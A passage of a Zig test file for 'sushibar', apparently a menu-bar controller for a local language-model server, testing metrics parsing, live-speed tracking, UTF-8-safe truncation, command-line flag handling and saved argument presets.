        try std.testing.expect(s.prefilling);
        try std.testing.expectEqual(@as(?Read, null), s.read);
        try std.testing.expectEqual(@as(usize, 1), s.decoding.len);
        try std.testing.expectEqual(@as(?u64, 512), s.mem_mb);
    }
    // A fractional count of milliseconds is a count all the same.
    const frac = try parseMetrics(a, "{\"sessions\":[{\"request_id\":1,\"phase\":\"prefill\",\"prefill\":{\"total\":64530,\"cache\":0,\"processed\":39412,\"time_ms\":20000.5}}]}");
    try std.testing.expectEqual(@as(u8, 61), frac.read.?.percent);
}

test "metrics: an answer the client cannot read is a server that answers with nothing shown, never one that is offline" {
    try std.testing.expectEqual(@as(?Read, null), unreadable(.up).read);
    try std.testing.expect(!unreadable(.up).prefilling);
    try std.testing.expectEqual(Link.up, unreadable(.up).link);
}

test "metrics and header: out-of-range history floats and non-finite/huge rates are skipped cleanly" {
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();

    // Out-of-range JSON floats in history.samples (outside i64 / u64) must be skipped rather than overflowing @intFromFloat.
    const hist_body =
        \\{"history":{"fields":["t_ms","gen_tokens"],"samples":[[1e20,10],[-1e20,10],[1000,1e20],[2000,1e309],[3000,42]]}}
    ;
    const s = try parseMetrics(a, hist_body);
    try std.testing.expectEqual(@as(usize, 1), s.hist.len);
    try std.testing.expectEqual(@as(i64, 3000), s.hist[0].t_ms);
    try std.testing.expectEqual(@as(u64, 42), s.hist[0].gen);

    // Subnormal prefill_seconds/decode_seconds that overflow to +inf must not overwrite speeds with inf.
    const inf_body =
        \\{"requests":[
        \\  {"t_ms":100,"prompt_tokens":100,"cached_tokens":0,"outcome":"ok","prefill_seconds":1.0,"generated_tokens":50,"decode_seconds":2.0},
        \\  {"t_ms":200,"prompt_tokens":100,"cached_tokens":0,"outcome":"ok","prefill_seconds":1e-320,"generated_tokens":50,"decode_seconds":1e-320}
        \\]}
    ;
    const inf_s = try parseMetrics(a, inf_body);
    try std.testing.expectEqual(@as(?f64, 100.0), inf_s.finished_prefill_tps);
    try std.testing.expectEqual(@as(?f64, 25.0), inf_s.finished_tps);

    // buildHeader must not crash or emit saturated garbage when last_prefill is non-finite, negative, or >= 2^64.
    for ([_]f64{ 1e20, std.math.inf(f64), -5.0, std.math.nan(f64) }) |bad| {
        const h = try buildHeader(a, .{ .link = .up, .port = 12345, .model = "m", .last_prefill = bad });
        try std.testing.expectEqualStrings(dash, h.stats[1].value);
    }
}

test "fitNote: short cap or tight buffer never writes past cap or buf.len" {
    var big: [16]u8 = undefined;
    const r2 = fitNote(&big, "abcdef", 2);
    try std.testing.expectEqualStrings("ab", r2);
    try std.testing.expectEqualStrings("", fitNote(&big, "abcdef", 0));
    // Multibyte UTF-8 ("—" is 3 bytes) with cap 2 must back off to empty valid UTF-8.
    try std.testing.expectEqualStrings("", fitNote(&big, "\u{2014}abc", 2));

    // Tight output slice (len 2) with sentinel byte immediately after must not write OOB.
    var guarded: [8]u8 = @splat(0xAA);
    const r_tight = fitNote(guarded[0..2], "abcdef", 46);
    try std.testing.expectEqualStrings("ab", r_tight);
    try std.testing.expectEqual(@as(u8, 0xAA), guarded[2]);
}

test "tracker: a backward wall-clock jump resets the baseline instead of freezing live speed" {
    var tr: Tracker = .{};
    const r1 = [_]Row{.{ .request_id = 1, .generated = 10 }};
    const r2 = [_]Row{.{ .request_id = 1, .generated = 20 }};
    const r3 = [_]Row{.{ .request_id = 1, .generated = 30 }};
    const r4 = [_]Row{.{ .request_id = 1, .generated = 50 }};
    tr.observe(10_000, .{ .link = .up, .decoding = &r1 });
    tr.observe(11_000, .{ .link = .up, .decoding = &r2 });
    try std.testing.expectEqual(@as(?f64, 10.0), tr.live);
    // Wall clock jumps backward by 5 s: baseline must reset to 5_000 instead of staying stuck at 11_000.
    tr.observe(5_000, .{ .link = .up, .decoding = &r3 });
    try std.testing.expectEqual(@as(?f64, null), tr.live);
    tr.observe(6_000, .{ .link = .up, .decoding = &r4 });
    try std.testing.expectEqual(@as(?f64, 20.0), tr.live);
}

test "model load/unload error notes clear once a new op starts or the port's model state resolves" {
    // Failed load stays while the port is up with no model and not loading, or on a different port.
    try std.testing.expect(!modelStateClearsNote(.model_load, 12345, 12345, .up, false, false));
    try std.testing.expect(!modelStateClearsNote(.model_load, 12345, 12346, .up, true, true));
    // Clears when that port starts loading (e.g. from Web UI or Load button), loads a model, or goes offline.
    try std.testing.expect(modelStateClearsNote(.model_load, 12345, 12345, .up, true, false));
    try std.testing.expect(modelStateClearsNote(.model_load, 12345, 12345, .up, false, true));
    try std.testing.expect(modelStateClearsNote(.model_load, 12345, 12345, .offline, false, false));

    // Failed unload stays while the model is still loaded or when the server is not answering (.silent/.unauthorized);
    // clears once answering (.up/.metrics_off) with no model, or offline.
    try std.testing.expect(!modelStateClearsNote(.model_unload, 12345, 12345, .up, false, true));
    try std.testing.expect(!modelStateClearsNote(.model_unload, 12345, 12345, .silent, false, false));
    try std.testing.expect(!modelStateClearsNote(.model_unload, 12345, 12345, .unauthorized, false, false));
    try std.testing.expect(modelStateClearsNote(.model_unload, 12345, 12345, .up, false, false));
    try std.testing.expect(modelStateClearsNote(.model_unload, 12345, 12345, .metrics_off, false, false));
    try std.testing.expect(modelStateClearsNote(.model_unload, 12345, 12345, .offline, false, true));
    try std.testing.expect(modelStateClearsNote(.model_load, 12345, 12345, .metrics_off, false, true));
    try std.testing.expect(!modelStateClearsNote(.model_load, 12345, 12345, .silent, true, true));

    // Server and update notes are untouched by model state or model ops.
    try std.testing.expect(!modelStateClearsNote(.server, 12345, 12345, .up, true, true));
    try std.testing.expect(!modelStateClearsNote(.update, 12345, 12345, .up, true, true));
    try std.testing.expect(modelOpClearsNote(.model_load, 12345, 12345));
    try std.testing.expect(modelOpClearsNote(.model_unload, 12345, 12345));
    try std.testing.expect(!modelOpClearsNote(.model_load, 12345, 12346));
    try std.testing.expect(!modelOpClearsNote(.server, 12345, 12345));
    try std.testing.expect(!checkReplacesNote(.model_load));
    try std.testing.expect(!recoveryClearsNote(.model_load, 12345, 12345));
}

test "tracker: saturates u64 token deltas across decode sessions without overflow" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();

    const body1 =
        \\{"sessions":[{"request_id":1,"phase":"decode","generated_tokens":0},{"request_id":2,"phase":"decode","generated_tokens":0}]}
    ;
    const body2 =
        \\{"sessions":[{"request_id":1,"phase":"decode","generated_tokens":10000000000000000000},{"request_id":2,"phase":"decode","generated_tokens":10000000000000000000}]}
    ;
    const s1 = try parseMetrics(a, body1);
    const s2 = try parseMetrics(a, body2);

    var tr: Tracker = .{};
    tr.observe(1000, s1);
    tr.observe(2000, s2);
    try std.testing.expect(tr.live != null and std.math.isFinite(tr.live.?));
}

test "V1-11: sushibar argsApiKey honors --admin-key and --admin-key-env and prefers admin key" {
    try std.testing.expectEqualStrings("adm1", argsApiKey(procargs(&.{ "sushi", "--serve", "--admin-key", "adm1" })).?);
    try std.testing.expectEqualStrings("adm-env", argsApiKey(procargsEnv(&.{ "sushi", "--serve", "--admin-key-env", "ADM" }, &.{"ADM=adm-env"})).?);
    // Split flags: admin key wins regardless of flag order so admin endpoints never 401.
    try std.testing.expectEqualStrings("adm", argsApiKey(procargs(&.{ "sushi", "--serve", "--api-key", "api", "--admin-key", "adm" })).?);
    try std.testing.expectEqualStrings("adm", argsApiKey(procargs(&.{ "sushi", "--serve", "--admin-key", "adm", "--api-key", "api" })).?);
    // Last flag wins within the admin pair.
    try std.testing.expectEqualStrings("adm2", argsApiKey(procargsEnv(&.{ "sushi", "--admin-key-env", "A", "--admin-key", "adm2" }, &.{"A=adm1"})).?);
    try std.testing.expectEqualStrings("adm1", argsApiKey(procargsEnv(&.{ "sushi", "--admin-key", "adm2", "--admin-key-env", "A" }, &.{"A=adm1"})).?);
    // Missing/empty admin env falls back cleanly to api env even when env order differs.
    try std.testing.expectEqualStrings("api-env", argsApiKey(procargsEnv(&.{ "sushi", "--api-key-env", "API_K", "--admin-key-env", "ADM_K" }, &.{ "API_K=api-env", "ADM_K=" })).?);
    try std.testing.expectEqualStrings("api-env", argsApiKey(procargsEnv(&.{ "sushi", "--api-key-env", "API_K", "--admin-key-env", "ADM_K" }, &.{"API_K=api-env"})).?);
    // Consumed flag values never masquerade as the next flag.
    try std.testing.expectEqualStrings("--admin-key", argsApiKey(procargs(&.{ "sushi", "--api-key", "--admin-key", "--port", "8080" })).?);
}

test "V1-12: sushibar argsServe uses last --port occurrence" {
    try std.testing.expect(!argsServe(procargs(&.{ "sushi", "--serve", "--port", "8080", "--port", "9090" }), 8080));
    try std.testing.expect(argsServe(procargs(&.{ "sushi", "--serve", "--port", "8080", "--port", "9090" }), 9090));
    try std.testing.expect(!argsServe(procargs(&.{ "sushi", "--serve", "--port=8080", "--port", "9090" }), 8080));
    try std.testing.expect(argsServe(procargs(&.{ "sushi", "--serve", "--port=8080", "--port", "9090" }), 9090));
    try std.testing.expect(!argsServe(procargs(&.{ "sushi", "--serve", "--port", "8080", "--port=9090" }), 8080));
    try std.testing.expect(argsServe(procargs(&.{ "sushi", "--serve", "--port", "8080", "--port=9090" }), 9090));
}

test "V1-35: sushibar parseArgs does not swallow --help or -h after --port" {
    try std.testing.expectEqual(Command.help, parseArgs(&.{ "--port", "--help" }));
    try std.testing.expectEqual(Command.help, parseArgs(&.{ "--port", "-h" }));
    try std.testing.expectEqual(Command.help, parseArgs(&.{ "--port", "--help", "--unknown" }));
}

test "V1-36: sushibar prefillOf rejects fractional token counts while flooring fractional time_ms" {
    var arena: std.heap.ArenaAllocator = .init(std.testing.allocator);
    defer arena.deinit();
    const a = arena.allocator();

    for ([_][]const u8{
        "{\"sessions\":[{\"request_id\":1,\"phase\":\"prefill\",\"prefill\":{\"total\":10.5,\"cache\":0,\"processed\":9,\"time_ms\":12}}]}",
        "{\"sessions\":[{\"request_id\":1,\"phase\":\"prefill\",\"prefill\":{\"total\":10,\"cache\":1.5,\"processed\":9,\"time_ms\":12}}]}",
        "{\"sessions\":[{\"request_id\":1,\"phase\":\"prefill\",\"prefill\":{\"total\":10,\"cache\":0,\"processed\":9.2,\"time_ms\":12}}]}",
    }) |bad| {
        const s = try parseMetrics(a, bad);
        try std.testing.expectEqual(@as(?Read, null), s.read);
    }

    // Whole floats on token fields and fractional time_ms are accepted.
    const ok = try parseMetrics(a, "{\"sessions\":[{\"request_id\":1,\"phase\":\"prefill\",\"prefill\":{\"total\":10.0,\"cache\":0.0,\"processed\":9.0,\"time_ms\":12.7}}]}");
    try std.testing.expect(ok.read != null);
    try std.testing.expectEqual(@as(u8, 90), ok.read.?.percent);
}

test "V1-37: sushibar parsePort rejects underscores and leading plus" {
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{ "--port", "8_0" }).refused.reason);
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{ "--port", "+80" }).refused.reason);
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{"--port=8_0"}).refused.reason);
    try std.testing.expectEqual(Reason.bad_port, parseArgs(&.{"--port=+80"}).refused.reason);
    try std.testing.expect(parsePortText("8_0") == null);
    try std.testing.expect(parsePortText("+80") == null);
}

test "issue 1366: tokenizeCustomArgs handles quotes, escapes, newlines, comments, prefix stripping, and unclosed quotes" {
    var buf: [1024]u8 = undefined;
    var out: TokenizedArgs = .{};

    // Multi-line flags with `#` full-line comments, single/double quotes, escapes, and leading `sushi serve`.
    const raw =
        \\# my coding server
        \\sushi serve --model-dir "/Users/me/My Models" --kv-quant '8'
        \\  --idle-evict-secs 1800 --system-prompt "say \"hi\" \\ now"
        \\  --model path\ with\ space
    ;
    try tokenizeCustomArgs(raw, &buf, &out);
    const toks = out.slice();
    try std.testing.expectEqual(@as(usize, 10), toks.len);
    try std.testing.expectEqualStrings("--model-dir", toks[0]);
    try std.testing.expectEqualStrings("/Users/me/My Models", toks[1]);
    try std.testing.expectEqualStrings("--kv-quant", toks[2]);
    try std.testing.expectEqualStrings("8", toks[3]);
    try std.testing.expectEqualStrings("--idle-evict-secs", toks[4]);
    try std.testing.expectEqualStrings("1800", toks[5]);
    try std.testing.expectEqualStrings("--system-prompt", toks[6]);
    try std.testing.expectEqualStrings("say \"hi\" \\ now", toks[7]);
    try std.testing.expectEqualStrings("--model", toks[8]);
    try std.testing.expectEqualStrings("path with space", toks[9]);

    // Leading `/opt/homebrew/bin/sushi --serve` also strips cleanly.
    try tokenizeCustomArgs("/opt/homebrew/bin/sushi --serve --no-vision", &buf, &out);
    try std.testing.expectEqual(@as(usize, 1), out.len);
    try std.testing.expectEqualStrings("--no-vision", out.tokens[0]);

    // Bare `sushi --no-vision` strips `sushi` without eating `--no-vision`.
    try tokenizeCustomArgs("sushi --no-vision", &buf, &out);
    try std.testing.expectEqual(@as(usize, 1), out.len);
    try std.testing.expectEqualStrings("--no-vision", out.tokens[0]);

    // Unclosed double or single quote returns `error.UnclosedQuote` (and validateCustomArgs reports it).
    try expectError(error.UnclosedQuote, tokenizeCustomArgs("--model \"/unclosed", &buf, &out));
    try expectError(error.UnclosedQuote, tokenizeCustomArgs("--model '/unclosed", &buf, &out));
    try std.testing.expectEqual(@as(?CustomArgsError, null), validateCustomArgs("--model /tmp/m --no-vision"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.UnclosedQuote), validateCustomArgs("--model \"/unclosed"));

    // Bare leading `serve` / `--serve` strips cleanly too.
    try tokenizeCustomArgs("serve --no-vision", &buf, &out);
    try std.testing.expectEqual(@as(usize, 1), out.len);
    try std.testing.expectEqualStrings("--no-vision", out.tokens[0]);
    try tokenizeCustomArgs("--serve --kv-quant 8", &buf, &out);
    try std.testing.expectEqual(@as(usize, 2), out.len);
    try std.testing.expectEqualStrings("--kv-quant", out.tokens[0]);

    // Unquoted leading `~` / `~/` expands against HOME; quoted or escaped stays literal.
    try tokenizeCustomArgsWithHome("--model-dir ~/models --model ~ --system-prompt \"~/literal\" --api-key '~/lit' --log-file \\~/esc", "/Users/alice/", &buf, &out);
    try std.testing.expectEqual(@as(usize, 10), out.len);
    try std.testing.expectEqualStrings("/Users/alice/models", out.tokens[1]);
    try std.testing.expectEqualStrings("/Users/alice", out.tokens[3]);
    try std.testing.expectEqualStrings("~/literal", out.tokens[5]);
    try std.testing.expectEqualStrings("~/lit", out.tokens[7]);
    try std.testing.expectEqualStrings("~/esc", out.tokens[9]);
}

test "issue 1366: buildServerArgv, LAN --host dedup, effectiveCommandPreview, and presets persistence" {
    var str_buf: [512]u8 = undefined;
    var argv_buf: [32][*:0]const u8 = undefined;

    // LAN on without custom --host appends --host 0.0.0.0 before extra args.
    const a1 = try buildServerArgv("/bin/sushi", "12345", true, &.{ "--no-vision", "--kv-quant", "8" }, &str_buf, &argv_buf);
    try std.testing.expectEqual(@as(usize, 9), a1.len);
    try std.testing.expectEqualStrings("--host", std.mem.span(a1[4]));
    try std.testing.expectEqualStrings("0.0.0.0", std.mem.span(a1[5]));
    try std.testing.expectEqualStrings("--no-vision", std.mem.span(a1[6]));
    try std.testing.expectEqualStrings("8", std.mem.span(a1[8]));

    // LAN on WITH custom --host suppresses duplicate --host 0.0.0.0.
    const a2 = try buildServerArgv("/bin/sushi", "12345", true, &.{ "--host", "192.168.1.5", "--no-vision" }, &str_buf, &argv_buf);
    try std.testing.expectEqual(@as(usize, 7), a2.len);
    try std.testing.expectEqualStrings("--host", std.mem.span(a2[4]));
    try std.testing.expectEqualStrings("192.168.1.5", std.mem.span(a2[5]));

    // `--host=...` does not satisfy `argsHaveHost` and is rejected as EqualsJoinedFlag.
    try std.testing.expect(!argsHaveHost(&.{"--host=::"}));
    try std.testing.expectEqual(@as(?CustomArgsError, error.EqualsJoinedFlag), validateTokens(&.{"--host=::"}));
    try std.testing.expectEqual(@as(?CustomArgsError, error.EqualsJoinedFlag), validateCustomArgs("--kv-quant=8"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.ConflictingPortFlag), validateCustomArgs("--port 9999"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.ConflictingPortFlag), validateCustomArgs("--port=9999"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.ConflictingFlag), validateCustomArgs("-p hello"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.ConflictingFlag), validateCustomArgs("--prompt hello"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.ConflictingFlag), validateCustomArgs("--help"));
    try std.testing.expectEqual(@as(?CustomArgsError, error.ConflictingFlag), validateCustomArgs("--version"));
    try expectError(error.ConflictingFlag, buildServerArgv("/bin/sushi", "12345", false, &.{ "--port", "9999" }, &str_buf, &argv_buf));
    try expectError(error.ConflictingFlag, buildServerArgv("/bin/sushi", "12345", false, &.{"--port=9999"}, &str_buf, &argv_buf));
    try expectError(error.ConflictingFlag, buildServerArgv("/bin/sushi", "12345", false, &.{"--help"}, &str_buf, &argv_buf));
    try expectError(error.ConflictingFlag, buildServerArgv("/bin/sushi", "12345", false, &.{ "-p", "hi" }, &str_buf, &argv_buf));
    try std.testing.expect(argsHaveConflictingServeFlag(&.{"--help"}));
    try std.testing.expect(argsHaveConflictingServeFlag(&.{"-h"}));
    try std.testing.expect(argsHaveConflictingServeFlag(&.{"--version"}));
    try std.testing.expect(argsHaveConflictingServeFlag(&.{ "-p", "hi" }));
    try std.testing.expect(argsHaveConflictingServeFlag(&.{"--prompt=hi"}));
    try std.testing.expect(!argsHaveConflictingServeFlag(&.{ "--no-vision", "--kv-quant", "8" }));
    // Non-flag values containing `=` must not trip EqualsJoinedFlag.
    try std.testing.expectEqual(@as(?CustomArgsError, null), validateCustomArgs("--alias foo=bar --model /path/a=b --config-overrides '{\"k\":\"v\"}'"));

    // Home-expanded validation and preview share `expanded_args_cap` and stay in lockstep on long `$HOME`.
    var long_home: [240]u8 = @splat('h');
    long_home[0] = '/';
    var many_tilde: [512]u8 = undefined;
    var mt_w: std.Io.Writer = .fixed(&many_tilde);
    for (0..36) |k| {
        if (k > 0) try mt_w.writeByte(' ');
        try mt_w.writeAll("~/m");
    }
    const mt_raw = mt_w.buffered();
    var mt_prev_buf: [512]u8 = undefined;
    const mt_err = validateCustomArgsWithHome(mt_raw, &long_home);
    const mt_prev = effectiveCommandPreviewWithHome(&mt_prev_buf, 12345, false, mt_raw, &long_home);
    try std.testing.expectEqual(@as(?CustomArgsError, error.BufferTooSmall), mt_err);
    try std.testing.expect(mt_prev.is_error);
    var mt_store: PresetStore = .{};
    mt_store.slots[0].args.set(mt_raw);
    mt_store.active = 0;
    var mt_tip: [256]u8 = undefined;
    const mt_info = presetsButtonInfoWithHome(&mt_tip, .preset, &.{}, &mt_store, &long_home);
    try std.testing.expect(mt_info.active);
    try std.testing.expect(std.mem.indexOf(u8, mt_info.tip, "args too long") != null);

    // Short preset notes fit comfortably in `note_title_max`.
    for ([_]CustomArgsError{
        error.UnclosedQuote,
        error.TooManyArgs,
        error.BufferTooSmall,
        error.ConflictingPortFlag,
        error.ConflictingFlag,
        error.EqualsJoinedFlag,
    }) |e| {
        try std.testing.expect(customArgsShortNote(e).len <= note_title_max);
    }

    // `startedFailureNote` surfaces stderr refusal line before answering, and falls back when empty or answered.
    var nb: [160]u8 = undefined;
    try std.testing.expectEqualStrings(
        "Port 12345: error: unknown flag --bogus",
        startedFailureNote(&nb, .{ .pid = 42, .port = 12345, .answered = false }, .{ .code = 2 }, "[mem] init\nerror: unknown flag --bogus\n"),
    );
    try std.testing.expectEqualStrings(
        "Port 12345: server did not start (exit 2)",
        startedFailureNote(&nb, .{ .pid = 42, .port = 12345, .answered = false }, .{ .code = 2 }, ""),
    );
    try std.testing.expectEqualStrings(
        "Port 12345: server exited (exit 1)",
        startedFailureNote(&nb, .{ .pid = 42, .port = 12345, .answered = true }, .{ .code = 1 }, "error: late noise\n"),
    );
    try std.testing.expect(!modelStateClearsNote(.presets, 12345, 12345, .up, true, true));

    // Tilde preview expands unquoted ~/ against home.
    var hpbuf: [512]u8 = undefined;
    const p_home = effectiveCommandPreviewWithHome(&hpbuf, 12345, false, "--model-dir ~/models", "/Users/alice");
    try std.testing.expect(!p_home.is_error);
    try std.testing.expectEqualStrings("→ sushi --serve --port 12345 --model-dir /Users/alice/models", p_home.text);

    // Overflow errors stay distinct between argv slots and string capacity.
    var small_argv: [5][*:0]const u8 = undefined;
    try expectError(error.TooManyArgs, buildServerArgv("/bin/sushi", "12345", false, &.{ "a", "b" }, &str_buf, &small_argv));
    var small_str: [4]u8 = undefined;
    try expectError(error.BufferTooSmall, buildServerArgv("/bin/sushi", "12345", false, &.{"--no-vision"}, &small_str, &argv_buf));

    // Live effectiveCommandPreview shows full command or friendly error on unclosed quote.
    var prev_buf: [512]u8 = undefined;
    const p_ok = effectiveCommandPreview(&prev_buf, 12345, false, "sushi serve --model-dir \"/my models\" --no-vision");
    try std.testing.expect(!p_ok.is_error);
    try std.testing.expectEqualStrings("→ sushi --serve --port 12345 --model-dir \"/my models\" --no-vision", p_ok.text);
    const p_err = effectiveCommandPreview(&prev_buf, 12345, false, "--model \"/oops");
    try std.testing.expect(p_err.is_error);
    try std.testing.expect(std.mem.indexOf(u8, p_err.text, "Unclosed quote") != null);

    // PresetStore round-trips cleanly through `formatSavedWithPresets` / `parseSaved` and preserves backward compat.
    var store: PresetStore = .{};
    store.slots[0].name.set("Coding 512k");
    store.slots[0].args.set("--idle-evict-secs 1800\n--no-vision");
    store.slots[3].name.set("LAN \"Quoted\"");
    store.slots[3].args.set("sushi serve --model-dir '/Volumes/SSD/Models'");
    store.active = 3;

    var jbuf: [saved_max_bytes]u8 = undefined;
    const json = formatSavedWithPresets(&jbuf, 12345, &.{18802}, "Qwen-Test", true, store);
    const parsed = parseSaved(json);
    try std.testing.expectEqual(@as(?u16, 12345), parsed.port);
    try std.testing.expect(parsed.lan);
    try std.testing.expectEqualStrings("Qwen-Test", parsed.model());
    try std.testing.expectEqual(@as(?u8, 3), parsed.presets.active);
    try std.testing.expectEqualStrings("Coding 512k", parsed.presets.slots[0].name.get());
    try std.testing.expectEqualStrings("--idle-evict-secs 1800\n--no-vision", parsed.presets.slots[0].args.get());
    try std.testing.expectEqualStrings("LAN \"Quoted\"", parsed.presets.slots[3].name.get());
    try std.testing.expectEqualStrings("sushi serve --model-dir '/Volumes/SSD/Models'", parsed.presets.slots[3].args.get());

    // Old sushibar.json without presets loads cleanly with 5 empty slots & active == null.
    const old = parseSaved("{\"port\":12345,\"ports\":[18802],\"model\":\"M\",\"lan\":true}\n");
    try std.testing.expectEqual(@as(?u8, null), old.presets.active);
    try std.testing.expect(!old.presets.anyConfigured());

    // Out-of-range active_preset is safely ignored.
    const bad_ap = parseSaved("{\"port\":12345,\"active_preset\":99}\n");
    try std.testing.expectEqual(@as(?u8, null), bad_ap.presets.active);

    // Presets button indicator & tooltip reflect source precedence and surface invalid-quote errors.
    var tip_b: [256]u8 = undefined;
    const i_def = presetsButtonInfo(&tip_b, .default, &.{}, &store);
    try std.testing.expect(!i_def.active);
    const i_cli = presetsButtonInfo(&tip_b, .cli, &.{ "--no-vision", "--kv-quant", "8" }, &store);
    try std.testing.expect(i_cli.active);
    try std.testing.expect(std.mem.indexOf(u8, i_cli.tip, "CLI override") != null);
    const i_pre = presetsButtonInfo(&tip_b, .preset, &.{}, &store);
    try std.testing.expect(i_pre.active);
    try std.testing.expect(std.mem.indexOf(u8, i_pre.tip, "LAN \"Quoted\"") != null);

    var bad_store = store;
    bad_store.slots[3].args.set("--model \"/unclosed");
    const i_bad = presetsButtonInfo(&tip_b, .preset, &.{}, &bad_store);
    try std.testing.expect(i_bad.active);
    try std.testing.expect(std.mem.indexOf(u8, i_bad.tip, "unclosed quote") != null);
}

test "issue 1366: worst-case escaped PresetStore fits saved_max_bytes and preview truncation preserves valid UTF-8" {
    // Fill all 5 slots + model with control chars (6x JSON expansion `\u0001`): must fit & round-trip without returning "".
    var worst: PresetStore = .{};
    const full_name: [preset_name_max]u8 = @splat(0x01);
    const full_args: [preset_args_max]u8 = @splat(0x02);
    const full_model: [max_model]u8 = @splat(0x03);
    for (0..max_presets) |i| {
        worst.slots[i].name.set(&full_name);
        worst.slots[i].args.set(&full_args);
    }
    worst.active = 4;

    var jbuf: [saved_max_bytes]u8 = undefined;
    const encoded = formatSavedWithPresets(&jbuf, 65535, &.{ 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16 }, &full_model, true, worst);
    try std.testing.expect(encoded.len > 0);
    const decoded = parseSaved(encoded);
    try std.testing.expectEqual(@as(?u8, 4), decoded.presets.active);
    try std.testing.expectEqualStrings(&full_model, decoded.model());
    for (0..max_presets) |i| {
        try std.testing.expectEqualStrings(&full_name, decoded.presets.slots[i].name.get());
        try std.testing.expectEqualStrings(&full_args, decoded.presets.slots[i].args.get());
    }

    // Tight buffer returns "" instead of emitting truncated JSON.
    var tiny: [32]u8 = undefined;
    try std.testing.expectEqualStrings("", formatSavedWithPresets(&tiny, 12345, &.{}, "", false, worst));

    // Tight display buffers never cut a multi-byte UTF-8 sequence mid-codepoint (would make NSString return nil).
    const utf8_tok = "🍣—café";
    for (1..20) |cap| {
        var b: [20]u8 = undefined;
        try std.testing.expect(std.unicode.utf8ValidateSlice(formatCliTail(b[0..cap], &.{ "--model", utf8_tok })));
        try std.testing.expect(std.unicode.utf8ValidateSlice(compactArgsPreview(b[0..cap], "--model \"🍣—café")));
        try std.testing.expect(std.unicode.utf8ValidateSlice(effectiveCommandPreview(b[0..cap], 12345, false, "--model 🍣—café").text));
    }
}
